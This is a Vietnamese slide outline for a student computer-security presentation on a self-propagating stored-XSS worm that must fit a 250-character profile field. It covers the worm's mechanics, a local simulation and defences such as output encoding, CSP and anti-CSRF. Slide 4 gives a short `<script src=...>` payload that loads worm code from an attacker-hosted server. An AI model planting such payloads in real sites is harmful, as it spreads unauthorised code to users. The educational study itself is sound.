# Dàn ý PowerPoint — 10 slide (trình bày ~10 phút)

> Đề tài: **Self-Propagation XSS Worm qua trường Brief Description (giới hạn 250 ký tự)** — môn An toàn máy tính.
> Nhóm: Nguyễn Đức Quang (23001918, nhóm trưởng) · Nguyễn Văn Tài (23001927) · Hà Minh Quang (23001916).
>
> **Nguyên tắc trung thực:** phần demo trong bài là **mô hình mô phỏng cục bộ** + kiểm thử HTTP server, **không**
> phải khai thác Stored XSS trên hệ thống thật (chưa có ứng dụng lab được xác nhận). Mọi slide phải nói rõ điều này;
> **không** trình bày mô phỏng như một cuộc tấn công thật đã thành công.
>
> Hình minh họa ưu tiên **sơ đồ tự vẽ** (Mermaid trong `docs/architecture.md`) và **ảnh chụp màn hình từ chính mô hình chạy thật**
> (xem danh sách ảnh trong `docs/demo_guide.md`). Không dùng ảnh chụp giả làm bằng chứng thực nghiệm.

---

## Slide 1 — Giới thiệu đề tài & mục tiêu
- **Mục tiêu slide:** nêu đề tài, mục tiêu học tập, và thành viên nhóm.
- **Nội dung chính (bullet ngắn):**
  - Đề tài: nghiên cứu cơ chế XSS Worm tự lan truyền qua Stored XSS ở trường *Brief Description* (≤250 ký tự).
  - Mục tiêu: hiểu nguyên lý, mô phỏng an toàn, và phân tích phòng chống.
  - Thành viên + MSV (3 người).
- **Hình/sơ đồ:** logo trường/môn (nếu có); ảnh tiêu đề đơn giản.
- **Phụ trách:** Nguyễn Đức Quang.
- **Lời thoại gợi ý:** "Xin chào thầy và các bạn. Nhóm em gồm 3 thành viên, hôm nay trình bày đề tài XSS Worm tự lan truyền qua trường Brief Description bị giới hạn 250 ký tự. Mục tiêu của nhóm là hiểu rõ cơ chế và mô phỏng lại một cách an toàn trong môi trường lab."
- **Thời lượng:** ~0:40.
- **Nguồn hình:** tự tạo.

## Slide 2 — Bối cảnh & khái niệm Stored XSS
- **Mục tiêu slide:** giải thích XSS và Stored XSS một cách dễ hiểu.
- **Nội dung chính:**
  - XSS = chèn mã JS chạy trong trình duyệt nạn nhân, trong ngữ cảnh (origin) của ứng dụng. Phân loại: **OWASP A03 Injection · CWE-79**.
  - **Stored XSS**: mã độc được **lưu** trong máy chủ (vd trường hồ sơ) rồi hiển thị lại cho người khác → tấn công mọi người xem.
  - Luồng dữ liệu: **Nhập liệu → Lưu trữ (DB) → Hiển thị (không encode) → Trình duyệt thực thi**.
- **Hình/sơ đồ:** sơ đồ luồng dữ liệu input→storage→display (trích từ `architecture.md`).
- **Phụ trách:** Nguyễn Văn Tài.
- **Lời thoại gợi ý:** "XSS là lỗ hổng cho phép kẻ tấn công chèn mã JavaScript chạy trong trình duyệt của người dùng. Với Stored XSS, mã đó được lưu thẳng trong máy chủ — ví dụ trong trường mô tả hồ sơ — nên bất kỳ ai xem hồ sơ đó đều bị ảnh hưởng."
- **Thời lượng:** ~1:00.
- **Nguồn hình:** tự tạo (Mermaid).

## Slide 3 — Nguyên lý XSS Worm & self-propagation
- **Mục tiêu slide:** phân biệt XSS thường với XSS Worm.
- **Nội dung chính:**
  - XSS thường: gây hại một lần cho người xem.
  - **XSS Worm**: khi chạy, **tự ghi lại payload vào hồ sơ nạn nhân** → người xem tiếp theo lại bị lây → lan theo cấp số nhân.
  - Ví dụ lịch sử: worm *Samy* (MySpace, 2005).
  - 3 hành vi của worm trong bài: (a) tự kết bạn với attacker, (b) đổi *About me*, (c) ghi lại payload vào *Brief Description*.
  - Worm = **XSS (CWE-79)** đưa mã chạy trong phiên nạn nhân + **CSRF (CWE-352)** phát request sửa hồ sơ/kết bạn từ bên trong phiên.
- **Hình/sơ đồ:** sơ đồ chu trình lây lan (sequence diagram từ `architecture.md`).
- **Phụ trách:** Hà Minh Quang.
- **Lời thoại gợi ý:** "Điểm khác biệt khiến nó trở thành 'worm' là khả năng tự nhân bản: mã không chỉ gây hại một lần mà còn tự chép chính nó vào hồ sơ nạn nhân, nên nó lan rộng giống như worm Samy nổi tiếng năm 2005."
- **Thời lượng:** ~1:00.
- **Nguồn hình:** tự tạo (Mermaid).

## Slide 4 — Thách thức giới hạn 250 ký tự
- **Mục tiêu slide:** nêu khó khăn và hướng giải quyết.
- **Nội dung chính:**
  - Self-contained worm cần >1000 ký tự → không vừa trường 250 ký tự.
  - Giải pháp **link-based**: trong hồ sơ chỉ đặt con trỏ `<script src=...>`; toàn bộ logic nằm ở file ngoài.
  - Payload mẫu: `<script src=http://10.0.2.5:8000/w.js></script>` — **47/250 ký tự** (đã kiểm bằng `check_length.py`).
  - Kỹ thuật rút gọn: bỏ dấu nháy URL, IP + cổng ngắn, tên file ngắn (`w.js`).
- **Hình/sơ đồ:** ảnh chụp kết quả `python payload/check_length.py` (47/250, PASS) — ảnh thật.
- **Phụ trách:** Nguyễn Văn Tài.
- **Lời thoại gợi ý:** "Vì trường Brief Description chỉ cho 250 ký tự, ta không thể nhét cả worm vào đó. Giải pháp là chỉ đặt một đường dẫn tới file JavaScript bên ngoài — payload chỉ còn 47 ký tự, nhóm em đã kiểm chứng bằng script đếm ký tự."
- **Thời lượng:** ~1:10.
- **Nguồn hình:** ảnh thật từ terminal.

## Slide 5 — Kiến trúc & vai trò của JavaScript bên ngoài
- **Mục tiêu slide:** cho thấy bức tranh tổng thể và vì sao tách JS ra ngoài.
- **Nội dung chính:**
  - Sơ đồ: Nạn nhân ↔ Ứng dụng web ↔ Web server tấn công (host `w.js`).
  - **Phân biệt 3 giới hạn** (mục 2.1 architecture): (1) độ dài trường 250; (2) file ngoài không bị giới hạn; (3) việc mã có chạy do CSP/encoding/Same-Origin quyết định.
  - `exploit.py` / `python -m http.server` đóng vai web server host file.
- **Hình/sơ đồ:** sơ đồ kiến trúc (flowchart Mermaid từ `architecture.md`).
- **Phụ trách:** Hà Minh Quang.
- **Lời thoại gợi ý:** "Kiến trúc gồm ba thành phần. Quan trọng là phải phân biệt: giới hạn 250 ký tự chỉ áp cho chuỗi lưu trong hồ sơ; file JS bên ngoài dài tùy ý; còn việc mã có thực thi được hay không lại phụ thuộc vào chính sách của trình duyệt."
- **Thời lượng:** ~1:10.
- **Nguồn hình:** tự tạo (Mermaid).

## Slide 6 — Môi trường thử nghiệm & mô hình giả lập
- **Mục tiêu slide:** nói rõ phạm vi an toàn và mô hình mô phỏng.
- **Nội dung chính:**
  - **Chưa có ứng dụng lab được xác nhận** → nhóm xây **mô hình mô phỏng** `webroot/w.js` trên dữ liệu giả lập (samy/alice/boby) trong bộ nhớ.
  - Mô hình **chỉ ghi log**, **không** gửi request thật, **không** sửa tài khoản thật, **không** phát tán.
  - Bảng: môi trường thử nghiệm (được phép) vs hệ thống thật (không làm).
- **Hình/sơ đồ:** ảnh chụp log `node webroot/w.js` (ảnh thật).
- **Phụ trách:** Nguyễn Đức Quang.
- **Lời thoại gợi ý:** "Vì nhóm chưa xác nhận được ứng dụng lab thật, chúng em xây một mô hình mô phỏng chạy trên dữ liệu người dùng giả lập. Mô hình chỉ in log để minh họa luồng worm, tuyệt đối không gửi request hay sửa tài khoản thật."
- **Thời lượng:** ~1:00.
- **Nguồn hình:** ảnh thật từ terminal.

## Slide 7 — Quy trình kiểm thử & kết quả
- **Mục tiêu slide:** trình bày cách kiểm thử và kết quả thực tế.
- **Nội dung chính:**
  - Một lệnh gom tất cả: `python tests/run_all.py` → **12/12 PASS**.
  - Nhóm kiểm: cú pháp, độ dài payload, mô phỏng, HTTP server (200/Content-Type/khớp đĩa/404/**chặn path traversal**), không gọi mạng.
  - 4 trạng thái: PASS / FAIL / NOT RUN / **BLOCKED**.
- **Hình/sơ đồ:** ảnh chụp kết quả `run_all.py` (12/12 PASS) + bảng tổng hợp (từ `test_report.md`).
- **Phụ trách:** Nguyễn Đức Quang (demo) + Nguyễn Văn Tài (giải thích).
- **Lời thoại gợi ý:** "Toàn bộ kiểm thử cục bộ được gom vào một lệnh và cho kết quả 12/12 PASS. Chúng em kiểm cả việc server chặn truy cập file ngoài thư mục và việc mô hình không hề gọi mạng."
- **Thời lượng:** ~1:00.
- **Nguồn hình:** ảnh thật từ terminal.

## Slide 8 — Rủi ro, hạn chế & nội dung chưa xác minh
- **Mục tiêu slide:** trung thực về giới hạn.
- **Nội dung chính:**
  - **BLOCKED:** T2–T9, T13 — cần ứng dụng lab thật mới kiểm được việc khai thác, kết bạn, đổi hồ sơ, lan truyền thật.
  - Giả định chưa xác minh: ứng dụng mục tiêu, endpoint, CSRF token, IP placeholder, cách đếm ký tự.
  - Rủi ro của bài lab & cách kiểm soát: chạy trong VM cô lập, tài khoản giả lập, video unlisted.
- **Hình/sơ đồ:** bảng trạng thái (PASS 7 / BLOCKED 9).
- **Phụ trách:** Hà Minh Quang.
- **Lời thoại gợi ý:** "Nhóm em muốn nói rõ: phần khai thác trên ứng dụng thật hiện đang BLOCKED vì chưa có môi trường lab được xác nhận. Chúng em không tuyên bố đã tấn công thành công hệ thống thật."
- **Thời lượng:** ~0:50.
- **Nguồn hình:** tự tạo.

## Slide 9 — Biện pháp phòng chống (Mitigation)
- **Mục tiêu slide:** nêu cách chặn worm theo từng lớp.
- **Nội dung chính:**
  - **Output encoding** (escape `< > " '`) → payload thành text, không chạy (chặn gốc) — **CWE-79**.
  - **Sanitization** (whitelist, vd HTMLPurifier) → loại thẻ `script`/`onerror` — **CWE-79**.
  - **CSP** `script-src 'self'` (+nonce) → chặn tải JS từ origin ngoài — **CWE-79**.
  - **Anti-CSRF** + kiểm `Origin/Referer` + cookie `SameSite` → chặn request sửa hồ sơ/kết bạn — **CWE-352**.
  - **Lưu ý: HttpOnly KHÔNG đủ** — worm không đọc cookie mà chạy same-origin, trình duyệt tự đính cookie phiên vào request; phải dựa vào encoding+CSP và anti-CSRF+SameSite.
- **Hình/sơ đồ:** bảng "lớp bảo vệ → CWE" + hộp lưu ý HttpOnly (mục 7 `architecture.md`).
- **Phụ trách:** Hà Minh Quang.
- **Lời thoại gợi ý:** "Về phòng chống, quan trọng nhất là mã hóa output (chống CWE-79) để thẻ script thành văn bản. Kết hợp CSP chặn JS ngoài, và anti-CSRF + SameSite chặn request sửa hồ sơ (CWE-352). Em lưu ý một điểm dễ nhầm: HttpOnly KHÔNG chặn được worm này, vì nó không cần đọc cookie — nó chạy cùng origin và trình duyệt tự đính cookie vào request."
- **Thời lượng:** ~1:00.
- **Nguồn hình:** tự tạo.

## Slide 10 — Kết luận, phân công & khai báo sử dụng AI
- **Mục tiêu slide:** tổng kết, phân công, và khai báo AI trung thực.
- **Nội dung chính:**
  - Kết luận: đã hiểu & mô phỏng an toàn cơ chế worm; phần khai thác thật chờ môi trường lab.
  - Phân công: Quang (tổng hợp, mã, mở đầu, demo) · Tài (Stored XSS, giới hạn payload, web server) · Minh Quang (sơ đồ, slide, phòng chống, kết luận).
  - **Khai báo AI (mức 2):** "AI đóng vai trò đồng sáng tạo nội dung từng phần theo thiết kế của sinh viên; sinh viên biên tập lại, chỉnh sửa và chịu trách nhiệm nội dung." Cụ thể: ý tưởng, phạm vi an toàn và phân công do nhóm quyết định; AI hỗ trợ soạn khung tài liệu, mã mô phỏng và dàn ý; nhóm kiểm thử, chỉnh sửa và chịu trách nhiệm.
- **Hình/sơ đồ:** bảng phân công; logo "AI-assisted (mức 2)".
- **Phụ trách:** Nguyễn Đức Quang.
- **Lời thoại gợi ý:** "Kết lại, nhóm em đã mô phỏng an toàn cơ chế XSS Worm và phân tích phòng chống. Về sử dụng AI, nhóm áp dụng ở mức đồng sáng tạo: ý tưởng và phạm vi do nhóm quyết định, AI hỗ trợ soạn thảo, còn nhóm kiểm thử và chịu trách nhiệm cuối cùng. Em cảm ơn thầy và các bạn."
- **Thời lượng:** ~0:50.
- **Nguồn hình:** tự tạo.

---

### Tổng thời lượng dự kiến: ~9:40 (đệm chuyển cảnh → giữ dưới 10 phút).
### Cân đối người trình bày: Quang slide 1,6,7,10 · Tài slide 2,4,7 · Minh Quang slide 3,5,8,9.
